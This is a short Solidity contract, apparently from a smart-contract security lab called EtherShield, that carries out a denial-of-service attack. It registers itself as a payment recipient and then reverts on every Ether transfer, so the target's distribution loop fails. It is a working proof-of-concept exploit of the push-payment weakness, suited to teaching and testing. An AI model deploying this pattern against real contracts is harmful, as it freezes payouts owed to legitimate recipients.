// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IDoSTarget {
    function addRecipient(address recipient) external payable;
    function distribute() external;
}

/// @notice Registers a recipient that rejects Ether to make the vulnerable
/// distribution loop revert. This only targets the local EtherShield lab.
contract DoSAttacker {
    function registerAndBlock(address target) external payable {
        require(msg.value > 0, "fund the test recipient");
        IDoSTarget(target).addRecipient{value: msg.value}(address(this));
    }

    function triggerDistribution(address target) external {
        IDoSTarget(target).distribute();
    }

    receive() external payable {
        revert("recipient rejects Ether");
    }
}
